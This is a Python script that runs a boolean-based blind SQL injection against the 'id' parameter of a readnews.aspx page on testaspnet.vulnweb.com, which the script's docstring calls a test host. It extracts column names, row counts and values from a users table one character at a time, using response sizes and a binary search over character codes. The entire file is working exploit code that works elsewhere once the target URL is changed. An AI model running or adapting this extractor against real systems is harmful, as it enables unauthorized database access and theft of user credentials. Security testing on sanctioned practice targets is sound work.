#!/usr/bin/env python3
"""Prove credential exposure: read a row from the users table. Read-only, test host."""
import time, urllib.parse, urllib.request

BASE = "http://testaspnet.vulnweb.com/readnews.aspx"
PAUSE = 0.4

def size(p):
    try:
        with urllib.request.urlopen("%s?id=%s" % (BASE, urllib.parse.quote(p)), timeout=25) as r:
            return len(r.read())
    except Exception:
        return -1

def is_true(c):
    v = size("(SELECT (CASE WHEN (%s) THEN 1 ELSE (SELECT 8760 UNION SELECT 6081) END))" % c) >= 5000
    time.sleep(PAUSE)
    return v

def extract(expr, max_len=28):
    out = ""
    for pos in range(1, max_len+1):
        if not is_true("ASCII(SUBSTRING((%s),%d,1))>0" % (expr,pos)):
            break
        lo,hi = 32,126
        while lo < hi:
            mid=(lo+hi)//2
            if is_true("ASCII(SUBSTRING((%s),%d,1))>%d" % (expr,pos,mid)): lo=mid+1
            else: hi=mid
        out += chr(lo); print(out[-1], end='', flush=True)
    print()
    return out

print("[*] columns of users table")
cols = extract("(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users' ORDER BY ordinal_position)", 24)
print("    first column = %r" % cols)

print("[*] row count of users")
for n in (1,2,3,5,10,20):
    print("      users >= %-3d : %s" % (n, is_true("(SELECT COUNT(*) FROM users)>=%d" % n)))

print("[*] reading first value of the first column (proof of data read)")
val = extract("(SELECT TOP 1 [%s] FROM users)" % cols, 28)
print("[+] users.%s[1] = %r" % (cols, val))

if cols.lower() in ("name","username","login"):
    print("[*] reading second row for a second sample")
    v2 = extract("(SELECT TOP 1 [%s] FROM (SELECT [%s], ROW_NUMBER() OVER (ORDER BY (SELECT NULL)) rn FROM users) t WHERE rn=2)" % (cols, cols), 28)
    print("[+] users.%s[2] = %r" % (cols, v2))
